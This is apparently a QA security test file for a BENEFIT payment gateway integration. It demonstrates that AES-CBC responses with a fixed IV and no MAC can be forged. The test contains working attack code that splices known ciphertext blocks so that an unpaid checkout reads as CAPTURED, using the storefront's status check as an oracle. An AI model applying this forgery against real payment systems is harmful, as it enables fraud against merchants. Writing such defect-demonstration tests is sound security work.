import crypto from "crypto"

/**
 * QA security review (defect demonstration, expected to FAIL until fixed).
 *
 * BENEFIT payment_init responses are authenticated only by AES-256-CBC encryption with a fixed IV and no MAC.
 * The shopper sees the request trandata (ciphertext of a parameter string they almost entirely know) in the
 * redirect URL, and createCheckout in payment_init mode never calls BENEFIT, so any number of these can be made.
 * From known plaintext/ciphertext block pairs a shopper can append blocks to their own session's request ciphertext
 * so that it decrypts to "...trackid=<own>&...udf1=<own session>...&<16 junk bytes>result=CAPTURED". The junk block
 * must end in "&" (about 1 in 256 candidates), which the attacker learns by submitting candidates to the public
 * return route and asking the storefront to authorize. No resource key is used by the attacker below.
 */
describe("QA: BENEFIT response forgery without the resource key", () => {
  const { benefit } = require("../gateways/benefit")
  const creds = { tranportal_id: "qatranportal01", tranportal_password: "s3cretPw!", resource_key: crypto.randomBytes(16).toString("hex") }
  const IV = Buffer.from("PGKEYENCDECIVSPC") // public constant from the merchant kit
  const RETURN = (ref: string) => `https://api.sedra.one/sedra/payments/return/${ref}`
  const xor = (a: Buffer, b: Buffer) => Buffer.from(a.map((x, i) => x ^ b[i]))

  /** What the attacker can rebuild: the request parameter string, with the (unknown) password as placeholders. */
  function knownPlain(ref: string, amount: string, pwLen: number) {
    const tid = ref.replace(/[^A-Za-z0-9]/g, "").slice(-20)
    const f: Array<[string, string]> = [["amt", amount], ["action", "1"], ["responseURL", RETURN(ref)], ["errorURL", RETURN(ref)], ["trackid", tid], ["currencycode", "048"], ["langid", "USA"], ["id", creds.tranportal_id]]
    const before = f.map(([k, v]) => `${k}=${encodeURIComponent(v)}`).join("&") + "&password="
    const after = "&" + [["udf1", ref], ["udf2", ""], ["udf3", ""], ["udf4", "Sedra"], ["udf5", ""]].map(([k, v]) => `${k}=${encodeURIComponent(v)}`).join("&") + "&"
    return { bytes: Buffer.concat([Buffer.from(before), Buffer.alloc(pwLen), Buffer.from(after)]), unknownFrom: before.length, unknownTo: before.length + pwLen }
  }
  /** Known (ciphertext block, D(block)) pairs from one redirect URL. */
  function pairs(redirect: string, ref: string, amount: string, pwLen: number) {
    const ct = Buffer.from(new URL(redirect).searchParams.get("trandata")!, "hex")
    const { bytes, unknownFrom, unknownTo } = knownPlain(ref, amount, pwLen)
    const out: Array<{ c: Buffer; i: Buffer }> = []
    for (let b = 0; (b + 1) * 16 <= bytes.length; b++) {
      if (b * 16 < unknownTo && (b + 1) * 16 > unknownFrom) continue // block contains password bytes
      const prev = b === 0 ? IV : ct.subarray((b - 1) * 16, b * 16)
      out.push({ c: ct.subarray(b * 16, (b + 1) * 16), i: xor(bytes.subarray(b * 16, (b + 1) * 16), prev) })
    }
    return { ct, out }
  }

  it("a shopper can make their own unpaid session read as CAPTURED for the full amount", async () => {
    const ref = "payses_01JQAVICTIMSESSION0001"
    // Re-review R2 closed BENEFIT checkout (benefit.createCheckout now refuses), so the request ciphertexts the attacker
    // would see come from the same request builder (buildBenefitCheckout). The attack on fetchStatus is unchanged.
    const victim = await require("../gateways/benefit").buildBenefitCheckout(creds, "sandbox", { reference: ref, amount: 25, currency: "bhd", return_url: RETURN(ref) })
    const pwLen = creds.tranportal_password.length // in practice: try each length 1..32, at most 32x the attempts
    const { ct } = pairs(victim.redirect_url, ref, "25.000", pwLen)
    const T = Buffer.concat([Buffer.from("result=CAPTURED"), Buffer.from([1])]) // valid PKCS#7 final block
    let attempts = 0
    let forged: string | null = null
    for (let n = 0; n < 400 && !forged; n++) {
      // Other checkouts the attacker starts (no BENEFIT call is made for payment_init).
      const r2 = `payses_01JQATTACKER${String(n).padStart(6, "0")}`
      const co = await require("../gateways/benefit").buildBenefitCheckout(creds, "sandbox", { reference: r2, amount: 1, currency: "bhd", return_url: RETURN(r2) })
      for (const p of pairs(co.redirect_url, r2, "1.000", pwLen).out) {
        const candidate = Buffer.concat([ct, xor(p.i, T), p.c]).toString("hex")
        attempts++
        // Oracle: the same check Sedra runs when the storefront asks to authorize the session.
        const s = await benefit.fetchStatus(creds, "sandbox", victim.provider_ref, { reference: ref, returned: { trandata: candidate } })
        if (s.status === "captured" && Math.abs(s.amount - 25) < 0.0005) { forged = candidate; break }
      }
    }
    // A correct implementation must never report CAPTURED for a response BENEFIT did not produce.
    expect(forged ? `forged a CAPTURED response after ${attempts} candidates` : null).toBeNull()
  })
})
